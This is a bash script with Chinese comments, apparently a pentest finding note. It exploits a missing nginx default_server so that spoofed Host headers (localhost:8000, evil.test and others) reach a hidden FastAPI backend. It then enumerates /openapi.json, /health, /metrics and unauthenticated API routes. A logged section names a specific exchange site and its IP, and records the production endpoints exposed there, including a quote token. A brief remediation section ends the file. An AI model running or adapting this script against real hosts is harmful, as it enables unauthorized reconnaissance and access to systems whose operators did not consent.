#!/usr/bin/env bash
# =============================================================================
# Host 头未绑定 → nginx 把任意 Host 全部兜底转发给内部 FastAPI 后端
#   逐字绕过的是 nginx server_name 精确匹配：只绑了 a-exchage.com / www.a-exchage.com，
#   没有 default_server 返回 444/421，于是「任何其它 Host」都命中该 server 块并 proxy_pass
#   到 127.0.0.1:8000 的 FastAPI，等于把内部 API 全量搬到公网。
# =============================================================================
# 判据（三步，缺一不可）
#   1) 基线：Host 正确 → 前端 404 / 正常页面（size 大、text/html）
#   2) 换 Host 为非主站值 → 同路径返回 application/json，形如 Starlette 原生
#      {"detail":"Not Found"}（未匹配路由）或 {"error":{"code":...}}（业务层）
#   3) 决定性两端点：
#        GET /openapi.json → 200 + {"openapi":"3.1.0","info":{"title":...}}
#        GET /health       → 200 + {"status":"ok","checks":{"database":{"ok":true},"redis":...}}
#      两者同时成立即「内部后端被 vhost 兜底暴露」，无需任何凭据。
#
# 注意：千万不要只试 127.0.0.1 / localhost —— 很多 nginx 对回环 Host 有特判。
#       必须撒一批完全无关的 Host（evil.test / random.example.com / <随机串>.test），
#       本目标是「只要不是那两个白名单，全都放行」。
# =============================================================================
set -u
T="${T:-https://<target>}"
UA="${ARTEX_UA:-Mozilla/5.0}"
C="curl -sk --noproxy '*' -m 15"

echo '== 0. 基线（Host 正确）=='
$C -A "$UA" -H 'Host: <target-domain>' -o /dev/null -w '  base  HTTP %{http_code} size=%{size_download} ct=%{content_type}\n' "$T/health"

echo '== 1. Host 撒点（区分 404 前端 / 200 后端）=='
for H in 127.0.0.1:8000 localhost:8000 127.0.0.1 0.0.0.0:8000 api:8000 app:8000 backend:8000 \
         evil.test "rnd-$RANDOM.example.com" admin.<target-domain> api.<target-domain>; do
  printf '  %-34s ' "$H"
  $C -A "$UA" -H "Host: $H" -o h.bin -w 'HTTP %{http_code} size=%-7s ct=%-26s' "$T/health"
  head -c 70 h.bin | tr -d '\0' | tr '\n' ' '; echo
  sleep 1
done

echo '== 2. 决定性端点 =='
for p in /openapi.json /redoc /docs /health /metrics; do
  printf '  %-16s ' "$p"
  $C -A "$UA" -H 'Host: 127.0.0.1:8000' -o d.bin -w 'HTTP %{http_code} size=%-8s ct=%-24s' "$T$p"
  head -c 80 d.bin | tr -d '\0' | tr '\n' ' '; echo
  sleep 1
done

echo '== 3. 拿契约后按 openapi 逐条判鉴权分层 =='
echo '  # 先分辨哪些是零凭据可用（200）、哪些有 session/token 保护（401）'
for p in /api/rates /api/features /api/merchant/v1 /admin/api/users /api/me /api/orders; do
  printf '  %-24s ' "$p"
  $C -A "$UA" -H 'Host: 127.0.0.1:8000' -o a.bin -w 'HTTP %{http_code} size=%-6s ' "$T$p"
  head -c 90 a.bin | tr -d '\0' | tr '\n' ' '; echo
  sleep 1
done

# ============================== 实测实例 ==============================
# 【task#230 / work 110729 / finding_id=3031，2026-11-12 14:07–14:17 UTC】
#   目标 https://a-exchage.com （130.94.23.163，nginx/1.24.0 Ubuntu + Next.js + FastAPI）
#   基线 Host: a-exchage.com  /health → 404 / 18983B text/html（Next.js 前端）
#   命中 Host: 127.0.0.1:8000 /health → 200 / 216B application/json
#     {"status":"ok","checks":{"database":{"ok":true},"redis":{"ok":true},"rates":{...}},"env":"production"}
#   放行 Host（全部 200 真实 JSON）：127.0.0.1:8000 / localhost:8000 / 127.0.0.1 / 127.0.0.1:9999
#     / 0.0.0.0:8000 / api:8000 / app:8000 / backend:8000 / fastapi:8000 / localhost
#     / evil.test / random-<ts>.example.com / admin|pay|api|staging|next.a-exchage.com
#   拦截 Host（落前端 404）：a-exchage.com / www.a-exchage.com / a-exchage.com.（尾点）
#   /openapi.json → 200 / 190228B，title=A-EXCHANGE API version=0.1.0，paths=130（/admin/* 71 个）
#   /redoc → 200 / 895B "<title>A-EXCHANGE API - ReDoc"；/docs → 404（单独关了）
#   零凭据业务面：/api/rates 200（汇率+limits min 8000 max 500000）、/api/features 200、
#     /api/merchant/v1 200（provider=doverkapay Bearer）、POST /api/quote → 200 真实报价 + quote_token(gAAAAA... Fernet,740 字符)
#   受保护面（401 / 95B）：/admin/api/* 全系 session_missing；/api/me,/api/orders,/api/withdraw/options,
#     /api/partner/documents/* → token_missing
#   已关闭：POST /api/auth/dev → 403 dev_auth_disabled（AXE_DEV_AUTH 未开）；
#     /webhooks/loveandpay → 404「Вебхуки этого провайдера не используются」；/webhooks/veriffy → 404；
#     /api/emulator/* → 404（模拟器未挂载）
#
# 能力边界
#   * 只泄露「暴露面/契约/元数据 + 零凭据业务接口」，admin 数据面仍有 session 校验，别夸大成「后台已接管」
#   * 该技巧的增量在于：外部扫描器按正确 Host 扫只会看到 Next.js 前端 404（软 404 同形），
#     所有 /api/* 与 /admin/* 在正常 Host 下均不可见 → 手工撒 Host 才能看见真实攻击面
#   * 同一路径两种 Host 的 Content-Type 差异（text/html vs application/json）是最干净的判据
#
# 修复视角（供报告用）
#   nginx 加 default_server 返回 444/421 + 各 server 块显式 server_name + 后端 API 只 bind 127.0.0.1
#   且由独立 upstream 走内网域名；FastAPI 侧对 Host 做 TrustedHostMiddleware 白名单。